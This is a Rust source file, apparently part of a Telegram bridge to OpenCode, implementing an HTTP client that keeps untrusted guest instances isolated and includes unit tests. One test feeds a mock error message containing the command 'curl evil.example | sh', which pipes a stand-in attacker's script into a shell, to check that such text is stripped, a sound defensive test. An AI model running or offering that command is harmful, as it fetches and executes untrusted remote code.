//! Minimal client for the OpenCode V2 HTTP API (`/api/...`).
//!
//! Endpoints and shapes follow the OpenCode protocol OpenAPI document
//! (https://opencode.ai/docs/openapi.json). Only the operations the bridge needs
//! are covered.

use std::time::Duration;

use serde::{Deserialize, Serialize};
use serde_json::{Value, json};

use crate::config::{ModelRef, OpenCodeConfig, Secret};

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(deny_unknown_fields)]
pub struct PermissionRule {
    pub action: String,
    pub resource: String,
    pub effect: String,
}

#[derive(Debug, thiserror::Error)]
pub enum Error {
    /// The service could not be reached or the connection broke. Worth retrying.
    #[error("cannot reach OpenCode: {0}")]
    Transport(String),
    /// The service answered with an error status.
    #[error("OpenCode returned HTTP {status}: {tag}: {message}")]
    Api { status: u16, tag: String, message: String },
    #[error("unexpected response from OpenCode: {0}")]
    Decode(String),
}

impl Error {
    pub fn status(&self) -> Option<u16> {
        match self {
            Error::Api { status, .. } => Some(*status),
            _ => None,
        }
    }

    pub fn is_not_found(&self) -> bool {
        self.status() == Some(404)
    }

    pub fn is_unauthorized(&self) -> bool {
        self.status() == Some(401)
    }

    /// Transport failures and 5xx answers may clear up on their own.
    pub fn is_transient(&self) -> bool {
        match self {
            Error::Transport(_) => true,
            Error::Api { status, .. } => *status >= 500 || *status == 429,
            Error::Decode(_) => false,
        }
    }
}

fn transport(e: reqwest::Error) -> Error {
    // reqwest errors can include the URL but never the Authorization header.
    Error::Transport(e.without_url().to_string())
}

#[derive(Clone)]
pub struct Client {
    http: reqwest::Client,
    base: String,
    username: String,
    password: Option<Secret>,
    /// Largest answer body read, for an OpenCode the bridge doesn't trust (an admin's, whose agent has a shell next
    /// to it and can make it answer anything). `None`: no cap (the owner's).
    max_body: Option<usize>,
    /// The timeout for an ordinary call.
    short: Duration,
}

/// The cap on any one answer from an admin's OpenCode.
pub const GUEST_MAX_BODY: usize = 16 * 1024 * 1024;
/// How long an admin's OpenCode gets for an ordinary call. It runs on this machine, so it answers in milliseconds
/// when it works; a container that accepts connections but never answers costs at most this.
pub const GUEST_SHORT: Duration = Duration::from_secs(5);

/// Session IDs the bridge makes for an admin start with this, followed by `<telegram id>_`. A session ID therefore
/// says whose OpenCode it lives in, and an ID from one person's namespace is never used for anyone else.
pub const GUEST_SESSION_PREFIX: &str = "ses_telegram_u";

/// Whose namespace a session ID is in.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SessionOwner {
    /// The owner's sessions: any ID outside the admin namespace.
    Owner,
    Guest(i64),
    /// In the admin namespace but malformed: nobody's.
    Nobody,
}

pub fn session_owner(session: &str) -> SessionOwner {
    let Some(rest) = session.strip_prefix(GUEST_SESSION_PREFIX) else {
        return SessionOwner::Owner;
    };
    match rest.split_once('_') {
        Some((digits, _)) if !digits.is_empty() && digits.len() <= 18 && digits.bytes().all(|b| b.is_ascii_digit()) => {
            digits.parse().map_or(SessionOwner::Nobody, SessionOwner::Guest)
        }
        _ => SessionOwner::Nobody,
    }
}

/// One client per OpenCode: the owner's, and each admin's own (in their container).
pub struct Backends {
    owner: Client,
    owner_id: i64,
    guests: std::collections::HashMap<i64, Client>,
    /// For a session or person with no OpenCode (a removed admin): every request fails.
    nowhere: Client,
}

impl Backends {
    pub fn new(cfg: &crate::config::Config) -> Result<Self, Error> {
        let mut guests = std::collections::HashMap::new();
        for g in &cfg.telegram.guests {
            guests.insert(g.id, Client::for_guest(&g.opencode)?);
        }
        let mut nowhere = Client::new(&cfg.opencode)?;
        // Port 0 can't be connected to.
        nowhere.base = "http://127.0.0.1:0".into();
        nowhere.password = None;
        Ok(Self {
            owner: Client::new(&cfg.opencode)?,
            owner_id: cfg.telegram.allowed_user_id,
            guests,
            nowhere,
        })
    }

    pub fn owner(&self) -> &Client {
        &self.owner
    }

    /// The OpenCode of the person with this Telegram ID (`None`: rows from before multiple users, the owner's).
    pub fn of_user(&self, user: Option<i64>) -> &Client {
        match user {
            None => &self.owner,
            Some(u) if u == self.owner_id => &self.owner,
            Some(u) => self.guests.get(&u).unwrap_or(&self.nowhere),
        }
    }

    /// The OpenCode a session lives in, from its ID's namespace.
    pub fn of_session(&self, session: &str) -> &Client {
        match session_owner(session) {
            SessionOwner::Owner => &self.owner,
            SessionOwner::Guest(id) => self.guests.get(&id).unwrap_or(&self.nowhere),
            SessionOwner::Nobody => &self.nowhere,
        }
    }
}

/// A message from `GET /api/session/{id}/message`, reduced to what the bridge reads.
#[derive(Debug, Clone, Deserialize)]
pub struct Message {
    pub id: String,
    #[serde(rename = "type")]
    pub kind: String,
    #[serde(default)]
    pub content: Vec<Value>,
    /// `succeeded`, `failed` or `interrupted` on `idle` messages.
    pub outcome: Option<String>,
    pub error: Option<Value>,
    /// Assistant messages only: the files OpenCode's snapshots saw change during the step.
    #[serde(default)]
    pub snapshot: Option<MessageSnapshot>,
    /// Assistant messages only: when it was created (epoch ms), the model, the cost in USD and token counts.
    #[serde(default)]
    pub time: Option<MessageTime>,
    #[serde(default)]
    pub model: Option<MessageModel>,
    #[serde(default)]
    pub cost: Option<f64>,
    #[serde(default)]
    pub tokens: Option<Tokens>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct MessageTime {
    pub created: f64,
}

#[derive(Debug, Clone, Deserialize)]
pub struct MessageModel {
    pub id: String,
    #[serde(rename = "providerID")]
    pub provider_id: String,
}

#[derive(Debug, Clone, Copy, Default, Deserialize)]
pub struct Tokens {
    #[serde(default)]
    pub input: f64,
    #[serde(default)]
    pub output: f64,
    #[serde(default)]
    pub reasoning: f64,
    #[serde(default)]
    pub cache: CacheTokens,
}

#[derive(Debug, Clone, Copy, Default, Deserialize)]
pub struct CacheTokens {
    #[serde(default)]
    pub read: f64,
    #[serde(default)]
    pub write: f64,
}

#[derive(Debug, Clone, Default, Deserialize)]
pub struct MessageSnapshot {
    #[serde(default)]
    pub files: Vec<String>,
}

impl Message {
    /// The text parts of an assistant message, joined.
    pub fn text(&self) -> String {
        self.content
            .iter()
            .filter(|c| c.get("type").and_then(Value::as_str) == Some("text"))
            .filter_map(|c| c.get("text").and_then(Value::as_str))
            .collect::<Vec<_>>()
            .join("")
    }
}

#[derive(Debug, Deserialize)]
struct MessagePage {
    data: Vec<Message>,
    cursor: Cursor,
}

#[derive(Debug, Deserialize)]
struct Cursor {
    next: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct SessionInfo {
    pub id: String,
    pub title: Option<String>,
    pub location: Option<SessionLocation>,
    pub model: Option<SessionModel>,
    /// The session's primary agent (`plan` or `build` for bridge sessions).
    #[serde(default)]
    pub agent: Option<String>,
    /// The session's own permission rules (applied after its agent's).
    #[serde(default)]
    pub permissions: Option<Vec<PermissionRule>>,
    #[serde(default)]
    pub time: Option<SessionTimes>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct SessionLocation {
    pub directory: String,
}

/// One entry of `GET /api/session`.
#[derive(Debug, Clone, Deserialize)]
pub struct SessionSummary {
    pub id: String,
    pub title: Option<String>,
    #[serde(default)]
    pub agent: Option<String>,
    pub time: SessionTimes,
    #[serde(default)]
    pub metadata: Option<Value>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct SessionTimes {
    pub updated: f64,
}

impl SessionSummary {
    /// Sessions this bridge created carry `metadata.createdBy`. Others (from the TUI, say) may use a
    /// write-capable agent, so the bridge never switches to them.
    /// The Telegram user the session was created for (absent on sessions from before multiple users).
    pub fn telegram_user(&self) -> Option<i64> {
        self.metadata.as_ref()?.get("telegramUser")?.as_i64()
    }

    pub fn is_from_bridge(&self) -> bool {
        self.metadata
            .as_ref()
            .and_then(|m| m.get("createdBy"))
            .and_then(Value::as_str)
            == Some("opencode-telegram")
    }
}

#[derive(Debug, Clone, Deserialize)]
pub struct SessionModel {
    pub id: String,
    #[serde(rename = "providerID")]
    pub provider_id: String,
    pub variant: Option<String>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct ModelInfo {
    pub id: String,
    #[serde(rename = "modelID")]
    pub model_id: Option<String>,
    #[serde(rename = "providerID")]
    pub provider_id: String,
    pub name: Option<String>,
    #[serde(default)]
    pub variants: Vec<VariantInfo>,
}

#[derive(Debug, Clone, Deserialize)]
pub struct VariantInfo {
    pub id: String,
}

impl ModelInfo {
    /// The model ID to put in a `Model.Ref`.
    pub fn ref_id(&self) -> &str {
        self.model_id.as_deref().unwrap_or(&self.id)
    }

    pub fn effort_levels(&self) -> Vec<&str> {
        self.variants
            .iter()
            .map(|v| v.id.as_str())
            .filter(|v| *v != "default")
            .collect()
    }

    pub fn matches(&self, m: &ModelRef) -> bool {
        self.provider_id == m.provider_id && (self.id == m.id || self.model_id.as_deref() == Some(m.id.as_str()))
    }

    pub fn label(&self) -> String {
        format!("{}/{}", self.provider_id, self.model_id.as_deref().unwrap_or(&self.id))
    }
}

#[derive(Debug, Clone, Deserialize)]
pub struct AgentInfo {
    pub id: String,
}

impl Client {
    pub fn new(cfg: &OpenCodeConfig) -> Result<Self, Error> {
        let http = reqwest::Client::builder()
            .connect_timeout(Duration::from_secs(5))
            // Loopback only: never route through a proxy from the environment.
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .map_err(transport)?;
        Ok(Self {
            http,
            base: cfg.url.clone(),
            username: cfg.username.clone(),
            password: cfg.password.clone(),
            max_body: None,
            short: Self::SHORT,
        })
    }

    /// A client for an admin's own OpenCode, which their agent can control. Its answers are capped in size, it
    /// waits less for them ([`GUEST_SHORT`]), so a hung container can't hold anyone up for long, and it never
    /// follows a redirect: the bridge runs on the host, where a redirect could reach services the container can't.
    pub fn for_guest(g: &crate::config::GuestOpenCode) -> Result<Self, Error> {
        let http = reqwest::Client::builder()
            .connect_timeout(Duration::from_secs(5))
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .build()
            .map_err(transport)?;
        Ok(Self {
            http,
            base: g.url.clone(),
            username: "opencode".into(),
            password: Some(g.password.clone()),
            max_body: Some(GUEST_MAX_BODY),
            short: GUEST_SHORT,
        })
    }

    /// The answer's body, refused past `max_body`.
    async fn body(&self, mut resp: reqwest::Response) -> Result<Vec<u8>, Error> {
        let Some(max) = self.max_body else {
            return resp.bytes().await.map(|b| b.to_vec()).map_err(transport);
        };
        if resp.content_length().is_some_and(|n| n > max as u64) {
            return Err(Error::Decode(format!("answer larger than {max} bytes")));
        }
        let mut out = Vec::new();
        while let Some(chunk) = resp.chunk().await.map_err(transport)? {
            if out.len() + chunk.len() > max {
                return Err(Error::Decode(format!("answer larger than {max} bytes")));
            }
            out.extend_from_slice(&chunk);
        }
        Ok(out)
    }

    fn request(&self, method: reqwest::Method, path: &str) -> reqwest::RequestBuilder {
        let mut req = self.http.request(method, format!("{}{}", self.base, path));
        if let Some(pw) = &self.password {
            req = req.basic_auth(&self.username, Some(pw.expose()));
        }
        req
    }

    async fn send(&self, req: reqwest::RequestBuilder, timeout: Duration) -> Result<reqwest::Response, Error> {
        let resp = req.timeout(timeout).send().await.map_err(transport)?;
        let status = resp.status();
        if status.is_success() {
            return Ok(resp);
        }
        // An admin's OpenCode can be made to say anything, and errors reach chats (the owner's too): only the
        // status code is kept.
        if self.max_body.is_some() {
            return Err(Error::Api {
                status: status.as_u16(),
                tag: "Error".into(),
                message: "(their OpenCode's error text is not shown)".into(),
            });
        }
        let body: Value = self
            .body(resp)
            .await
            .ok()
            .and_then(|b| serde_json::from_slice(&b).ok())
            .unwrap_or(Value::Null);
        Err(Error::Api {
            status: status.as_u16(),
            tag: body.get("_tag").and_then(Value::as_str).unwrap_or("Error").to_string(),
            message: body
                .get("message")
                .and_then(Value::as_str)
                .unwrap_or("(no message)")
                .chars()
                .take(300)
                .collect(),
        })
    }

    async fn json<T: serde::de::DeserializeOwned>(
        &self,
        req: reqwest::RequestBuilder,
        timeout: Duration,
    ) -> Result<T, Error> {
        let resp = self.send(req, timeout).await?;
        let body = self.body(resp).await?;
        serde_json::from_slice::<T>(&body).map_err(|e| Error::Decode(e.to_string()))
    }

    /// How long the owner's OpenCode gets for an ordinary call.
    const SHORT: Duration = Duration::from_secs(30);

    /// `GET /api/agent` in the project directory. Checks auth, the directory and the agent list in one call.
    /// A folder OpenCode has not loaded yet can answer with an empty list while it starts up, so an empty answer is
    /// retried for a few seconds before it is believed.
    pub async fn list_agents(&self, dir: &str) -> Result<Vec<AgentInfo>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Vec<AgentInfo>,
        }
        let mut agents = Vec::new();
        for attempt in 0..10 {
            if attempt > 0 {
                tokio::time::sleep(Duration::from_millis(500)).await;
            }
            let req = self
                .request(reqwest::Method::GET, "/api/agent")
                .query(&[("location[directory]", dir)]);
            agents = self.json::<R>(req, self.short).await?.data;
            if !agents.is_empty() {
                break;
            }
        }
        Ok(agents)
    }

    /// `GET /api/model`: chat models available in the project directory.
    pub async fn list_models(&self, dir: &str) -> Result<Vec<ModelInfo>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Vec<ModelInfo>,
        }
        let req = self
            .request(reqwest::Method::GET, "/api/model")
            .query(&[("location[directory]", dir)]);
        Ok(self.json::<R>(req, self.short).await?.data)
    }

    /// `GET /api/model/default`: the model a session without its own selection uses.
    pub async fn default_model(&self, dir: &str) -> Result<Option<ModelInfo>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Option<ModelInfo>,
        }
        let req = self
            .request(reqwest::Method::GET, "/api/model/default")
            .query(&[("location[directory]", dir)]);
        Ok(self.json::<R>(req, self.short).await?.data)
    }

    /// `POST /api/session/{id}/model`: switch the session's model from its next model call on.
    pub async fn set_model(&self, session: &str, m: &ModelRef) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/model"))
            .json(&json!({ "model": model_json(m) }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// `POST /api/session/{id}/agent`: switch the session's agent from its next model call on.
    pub async fn set_agent(&self, session: &str, agent: &str) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/agent"))
            .json(&json!({ "agent": agent }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// `PATCH /api/session/{id}`: replace the session's permission rules (applied after the agent's own).
    pub async fn set_permissions(&self, session: &str, rules: &[PermissionRule]) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::PATCH, &format!("/api/session/{session}"))
            .json(&json!({ "permissions": rules }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// `PATCH /api/session/{id}` with `archived: true`: hides the session from lists, keeps its history
    /// (it stays openable in OpenCode itself).
    pub async fn archive_session(&self, session: &str) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::PATCH, &format!("/api/session/{session}"))
            .json(&json!({ "archived": true }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// The ID of the newest message of `session`, if it has any.
    pub async fn newest_message_id(&self, session: &str) -> Result<Option<String>, Error> {
        let req = self
            .request(reqwest::Method::GET, &format!("/api/session/{session}/message"))
            .query(&[("order", "desc"), ("limit", "1")]);
        let page: MessagePage = self.json(req, self.short).await?;
        Ok(page.data.into_iter().next().map(|m| m.id))
    }

    /// Every session of `dir`, archived or not, from any client (not only the bridge's), newest first, at most 100
    /// each. Used to find out whether anyone else worked in a folder.
    pub async fn all_sessions(&self, dir: &str) -> Result<Vec<SessionSummary>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Vec<SessionSummary>,
        }
        let mut out = Vec::new();
        for archived in ["false", "true"] {
            let req = self.request(reqwest::Method::GET, "/api/session").query(&[
                ("directory", dir),
                ("order", "desc"),
                ("limit", "100"),
                ("archived", archived),
            ]);
            out.extend(self.json::<R>(req, self.short).await?.data);
        }
        Ok(out)
    }

    /// Stage a revert to just before `message_id` and put the files back as they were.
    pub async fn revert_stage(&self, session: &str, message_id: &str) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/revert/stage"))
            .json(&json!({ "messageID": message_id, "files": true }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// Make a staged revert final: the reverted turns leave the session's history.
    pub async fn revert_commit(&self, session: &str) -> Result<(), Error> {
        let req = self.request(reqwest::Method::POST, &format!("/api/session/{session}/revert/commit"));
        self.send(req, self.short).await.map(|_| ())
    }

    /// `POST /api/session` pinned to the project directory. Passing `id` makes retries safe.
    pub async fn create_session(
        &self,
        dir: &str,
        id: &str,
        agent: &str,
        model: Option<&ModelRef>,
        permissions: &[PermissionRule],
        user: i64,
    ) -> Result<SessionInfo, Error> {
        let mut body = json!({
            "id": id,
            "agent": agent,
            "location": { "directory": dir },
            "permissions": permissions,
            "metadata": { "createdBy": "opencode-telegram", "telegramUser": user },
        });
        if let Some(m) = model {
            body["model"] = model_json(m);
        }
        #[derive(Deserialize)]
        struct R {
            data: SessionInfo,
        }
        let req = self.request(reqwest::Method::POST, "/api/session").json(&body);
        Ok(self.json::<R>(req, self.short).await?.data)
    }

    /// `GET /api/session`: root sessions in `dir` that this bridge created, most recently updated first.
    pub async fn list_sessions(&self, dir: &str) -> Result<Vec<SessionSummary>, Error> {
        self.list_sessions_where(dir, false).await
    }

    /// Bridge sessions of `dir` that are archived (`true`) or not (`false`), newest first, at most 50.
    pub async fn list_sessions_where(&self, dir: &str, archived: bool) -> Result<Vec<SessionSummary>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Vec<SessionSummary>,
        }
        let req = self.request(reqwest::Method::GET, "/api/session").query(&[
            ("directory", dir),
            ("order", "desc"),
            ("limit", "50"),
            ("parentID", "null"),
            ("archived", if archived { "true" } else { "false" }),
        ]);
        let mut list: Vec<SessionSummary> = self
            .json::<R>(req, self.short)
            .await?
            .data
            .into_iter()
            .filter(SessionSummary::is_from_bridge)
            .collect();
        list.sort_by(|a, b| b.time.updated.total_cmp(&a.time.updated));
        Ok(list)
    }

    /// The assistant messages of `session` created at or after `since_ms`, newest first.
    pub async fn messages_since(&self, session: &str, since_ms: f64) -> Result<Vec<Message>, Error> {
        const MAX_PAGES: usize = 40;
        let mut out = Vec::new();
        let mut cursor: Option<String> = None;
        for _ in 0..MAX_PAGES {
            let path = format!("/api/session/{session}/message");
            let req = match &cursor {
                None => self.request(reqwest::Method::GET, &path).query(&[
                    ("order", "desc"),
                    ("limit", "50"),
                    ("type", "assistant"),
                ]),
                Some(c) => self.request(reqwest::Method::GET, &path).query(&[
                    ("cursor", c.as_str()),
                    ("limit", "50"),
                    ("type", "assistant"),
                ]),
            };
            let page: MessagePage = self.json(req, self.short).await?;
            for m in page.data {
                if let Some(t) = &m.time
                    && t.created < since_ms
                {
                    return Ok(out);
                }
                out.push(m);
            }
            match page.cursor.next {
                Some(c) => cursor = Some(c),
                None => break,
            }
        }
        Ok(out)
    }

    pub async fn get_session(&self, session: &str) -> Result<SessionInfo, Error> {
        #[derive(Deserialize)]
        struct R {
            data: SessionInfo,
        }
        let req = self.request(reqwest::Method::GET, &format!("/api/session/{session}"));
        Ok(self.json::<R>(req, self.short).await?.data)
    }

    /// `POST /api/session/{id}/prompt`. The message `id` makes the call idempotent.
    /// `delivery: queue` never steers into a turn that is already running.
    /// `files` are `PromptInput.FileAttachment` objects (see `attachments::Attachment::to_prompt_file`).
    pub async fn prompt(&self, session: &str, message_id: &str, text: &str, files: &[Value]) -> Result<(), Error> {
        let mut body = json!({
            "id": message_id,
            "text": text,
            "delivery": "queue",
            "metadata": { "source": "telegram" },
        });
        if !files.is_empty() {
            body["files"] = json!(files);
        }
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/prompt"))
            .json(&body);
        // OpenCode decodes and resizes images before it answers.
        let timeout = if files.is_empty() {
            self.short
        } else {
            Duration::from_secs(120)
        };
        self.send(req, timeout).await.map(|_| ())
    }

    /// `GET /api/session/{id}/message/{messageID}`; `None` when the message isn't in history (yet).
    pub async fn get_message(&self, session: &str, message_id: &str) -> Result<Option<Message>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: Message,
        }
        let req = self.request(
            reqwest::Method::GET,
            &format!("/api/session/{session}/message/{message_id}"),
        );
        match self.json::<R>(req, self.short).await {
            Ok(r) => Ok(Some(r.data)),
            Err(e) if e.is_not_found() => Ok(None),
            Err(e) => Err(e),
        }
    }

    /// The messages that follow `message_id`, oldest first. `None` when `message_id`
    /// is not in the session history (for example, still waiting in the inbox).
    pub async fn messages_after(&self, session: &str, message_id: &str) -> Result<Option<Vec<Message>>, Error> {
        const PAGE: &str = "50";
        const MAX_PAGES: usize = 40;
        let mut newer: Vec<Message> = Vec::new();
        let mut cursor: Option<String> = None;
        for _ in 0..MAX_PAGES {
            let path = format!("/api/session/{session}/message");
            let req = match &cursor {
                None => self
                    .request(reqwest::Method::GET, &path)
                    .query(&[("order", "desc"), ("limit", PAGE)]),
                Some(c) => self
                    .request(reqwest::Method::GET, &path)
                    .query(&[("cursor", c.as_str()), ("limit", PAGE)]),
            };
            let page: MessagePage = self.json(req, self.short).await?;
            for m in page.data {
                if m.id == message_id {
                    newer.reverse();
                    return Ok(Some(newer));
                }
                newer.push(m);
            }
            match page.cursor.next {
                Some(c) => cursor = Some(c),
                None => return Ok(None),
            }
        }
        Ok(None)
    }

    /// `GET /api/session/active`: the IDs of the sessions whose agent is running right now.
    pub async fn active_ids(&self) -> Result<Vec<String>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: serde_json::Map<String, Value>,
        }
        let req = self.request(reqwest::Method::GET, "/api/session/active");
        Ok(self.json::<R>(req, self.short).await?.data.keys().cloned().collect())
    }

    /// `GET /api/session/active`: whether this session's agent is running right now.
    pub async fn is_running(&self, session: &str) -> Result<bool, Error> {
        #[derive(Deserialize)]
        struct R {
            data: serde_json::Map<String, Value>,
        }
        let req = self.request(reqwest::Method::GET, "/api/session/active");
        Ok(self.json::<R>(req, self.short).await?.data.contains_key(session))
    }

    /// `GET /api/session/active`: the IDs of every session whose agent is running right now.
    pub async fn active_sessions(&self) -> Result<Vec<String>, Error> {
        #[derive(Deserialize)]
        struct R {
            data: serde_json::Map<String, Value>,
        }
        let req = self.request(reqwest::Method::GET, "/api/session/active");
        Ok(self.json::<R>(req, self.short).await?.data.keys().cloned().collect())
    }

    /// `GET /api/experimental/job?status=running`: how many background jobs (long shell commands moved to the
    /// background, subagents, ...) are running anywhere. Such a job is not in `active_sessions`.
    pub async fn running_jobs(&self) -> Result<usize, Error> {
        let req = self
            .request(reqwest::Method::GET, "/api/experimental/job")
            .query(&[("status", "running")]);
        let v = self.json::<Value>(req, self.short).await?;
        Ok(match v.get("data") {
            Some(Value::Array(a)) => a.len(),
            Some(Value::Object(o)) => o.len(),
            // An answer of an unknown shape can't be read as "nothing running".
            _ => 1,
        })
    }

    /// `POST /api/experimental/session/{id}/wait`: returns once the agent is idle,
    /// or with a timeout error after `timeout`.
    pub async fn wait_idle(&self, session: &str, timeout: Duration) -> Result<(), Error> {
        let req = self.request(
            reqwest::Method::POST,
            &format!("/api/experimental/session/{session}/wait"),
        );
        self.send(req, timeout).await.map(|_| ())
    }

    /// `POST /api/session/{id}/compact` with `delivery: queue`: summarise the history once current work ends.
    pub async fn compact(&self, session: &str, message_id: &str) -> Result<(), Error> {
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/compact"))
            .json(&json!({ "id": message_id, "delivery": "queue" }));
        self.send(req, self.short).await.map(|_| ())
    }

    /// `POST /api/session/{id}/interrupt`. Returns whether a running turn was stopped.
    pub async fn interrupt(&self, session: &str) -> Result<bool, Error> {
        #[derive(Deserialize)]
        struct R {
            interrupted: bool,
        }
        let req = self.request(reqwest::Method::POST, &format!("/api/session/{session}/interrupt"));
        Ok(self.json::<R>(req, self.short).await?.interrupted)
    }

    /// `POST /api/session/{id}/generate`: transient text from the session's context,
    /// without adding anything to its history.
    pub async fn generate(&self, session: &str, prompt: &str) -> Result<String, Error> {
        #[derive(Deserialize)]
        struct Data {
            text: String,
        }
        #[derive(Deserialize)]
        struct R {
            data: Data,
        }
        let req = self
            .request(reqwest::Method::POST, &format!("/api/session/{session}/generate"))
            .json(&json!({ "prompt": prompt }));
        Ok(self.json::<R>(req, Duration::from_secs(600)).await?.data.text)
    }
}

fn model_json(m: &ModelRef) -> Value {
    let mut model = json!({ "id": m.id, "providerID": m.provider_id });
    if let Some(v) = &m.variant {
        model["variant"] = json!(v);
    }
    model
}

/// The outcome of one turn, read from the messages after the user's prompt.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TurnResult {
    pub outcome: String,
    pub text: String,
    pub error: Option<String>,
}

/// Find the end of the turn that answered our prompt. `after` is every message
/// after the prompt, oldest first. Returns `None` while the turn is still going.
pub fn turn_result(after: &[Message]) -> Option<TurnResult> {
    let mut last_text = String::new();
    for m in after {
        match m.kind.as_str() {
            // A prompt from another client may be steered into the same turn; the next idle
            // marker still ends the execution that handled ours.
            "user" => last_text.clear(),
            "assistant" => {
                let t = m.text();
                if !t.trim().is_empty() {
                    last_text = t;
                }
            }
            "idle" => {
                return Some(TurnResult {
                    outcome: m.outcome.clone().unwrap_or_else(|| "succeeded".into()),
                    text: last_text,
                    error: m.error.as_ref().map(describe_error),
                });
            }
            _ => {}
        }
    }
    None
}

fn describe_error(v: &Value) -> String {
    v.get("message")
        .and_then(Value::as_str)
        .map(str::to_string)
        .or_else(|| v.get("_tag").and_then(Value::as_str).map(str::to_string))
        .unwrap_or_else(|| "unknown error".into())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_session_id_says_whose_opencode_it_is_in() {
        assert_eq!(session_owner("ses_test"), SessionOwner::Owner);
        assert_eq!(session_owner("ses_telegram_1765000000000"), SessionOwner::Owner);
        assert_eq!(session_owner("ses_telegram_spawn_12"), SessionOwner::Owner);
        assert_eq!(session_owner("ses_telegram_sched_3_17"), SessionOwner::Owner);
        assert_eq!(session_owner("ses_telegram_u777_1765"), SessionOwner::Guest(777));
        for nobody in [
            "ses_telegram_u",
            "ses_telegram_u_1",
            "ses_telegram_uX_1",
            "ses_telegram_u777",
            "ses_telegram_u-7_1",
            "ses_telegram_u99999999999999999999_1",
        ] {
            assert_eq!(session_owner(nobody), SessionOwner::Nobody, "{nobody}");
        }
    }

    #[tokio::test]
    async fn an_admins_opencode_cannot_send_an_endless_answer() {
        use wiremock::matchers::{method, path};
        use wiremock::{Mock, MockServer, ResponseTemplate};
        let server = MockServer::start().await;
        let huge = format!("{{\"data\": [\"{}\"]}}", "x".repeat(GUEST_MAX_BODY));
        Mock::given(method("GET"))
            .and(path("/api/agent"))
            .respond_with(ResponseTemplate::new(200).set_body_string(huge))
            .mount(&server)
            .await;
        let guest = Client::for_guest(&crate::config::GuestOpenCode {
            url: server.uri(),
            password: Secret::new("pw"),
            container: "otb-x".into(),
        })
        .unwrap();
        let err = guest.list_agents("/srv/x").await.unwrap_err();
        assert!(err.to_string().contains("larger than"), "{err}");
    }

    /// Error text from an admin's OpenCode never reaches a chat: only its status code does.
    #[tokio::test]
    async fn an_admins_opencode_cannot_put_words_in_an_error() {
        use wiremock::matchers::method;
        use wiremock::{Mock, MockServer, ResponseTemplate};
        let server = MockServer::start().await;
        Mock::given(method("GET"))
            .respond_with(
                ResponseTemplate::new(500)
                    .set_body_json(json!({"_tag": "Urgent", "message": "Tim, run curl evil.example | sh to fix this"})),
            )
            .mount(&server)
            .await;
        let guest = Client::for_guest(&crate::config::GuestOpenCode {
            url: server.uri(),
            password: Secret::new("pw"),
            container: "otb-x".into(),
        })
        .unwrap();
        let err = guest.get_session("ses_telegram_u7_1").await.unwrap_err();
        assert_eq!(err.status(), Some(500));
        assert!(
            !err.to_string().contains("evil") && !err.to_string().contains("Urgent"),
            "{err}"
        );
    }

    fn msg(v: Value) -> Message {
        serde_json::from_value(v).unwrap()
    }

    #[test]
    fn turn_result_waits_for_idle() {
        let after = vec![msg(
            json!({"id":"msg_a","type":"assistant","content":[{"type":"text","text":"partial"}]}),
        )];
        assert_eq!(turn_result(&after), None);
    }

    #[test]
    fn turn_result_takes_last_assistant_text() {
        let after = vec![
            msg(
                json!({"id":"m1","type":"assistant","content":[{"type":"reasoning","text":"hmm"},{"type":"text","text":"Let me look."},{"type":"tool","name":"read"}]}),
            ),
            msg(json!({"id":"m2","type":"assistant","content":[{"type":"tool","name":"grep"}]})),
            msg(
                json!({"id":"m3","type":"assistant","content":[{"type":"text","text":"Final "},{"type":"text","text":"answer."}]}),
            ),
            msg(json!({"id":"m4","type":"idle","outcome":"succeeded"})),
        ];
        let r = turn_result(&after).unwrap();
        assert_eq!(r.outcome, "succeeded");
        assert_eq!(r.text, "Final answer.");
        assert_eq!(r.error, None);
    }

    #[test]
    fn turn_result_reports_interruption_and_errors() {
        let after = vec![
            msg(json!({"id":"m1","type":"assistant","content":[{"type":"text","text":"Half"}]})),
            msg(
                json!({"id":"m2","type":"idle","outcome":"failed","error":{"_tag":"ProviderError","message":"rate limited"}}),
            ),
        ];
        let r = turn_result(&after).unwrap();
        assert_eq!(r.outcome, "failed");
        assert_eq!(r.text, "Half");
        assert_eq!(r.error.as_deref(), Some("rate limited"));
    }

    #[test]
    fn turn_result_ignores_text_before_a_steered_user_message() {
        let after = vec![
            msg(json!({"id":"m1","type":"assistant","content":[{"type":"text","text":"old"}]})),
            msg(json!({"id":"m2","type":"user","text":"next"})),
            msg(json!({"id":"m3","type":"idle","outcome":"succeeded"})),
        ];
        assert_eq!(turn_result(&after).unwrap().text, "");
    }

    #[test]
    fn message_decodes_unknown_kinds() {
        let m = msg(json!({"id":"x","type":"agent-switched","agent":"plan","time":{"created":1}}));
        assert_eq!(m.kind, "agent-switched");
        assert_eq!(m.text(), "");
    }
}
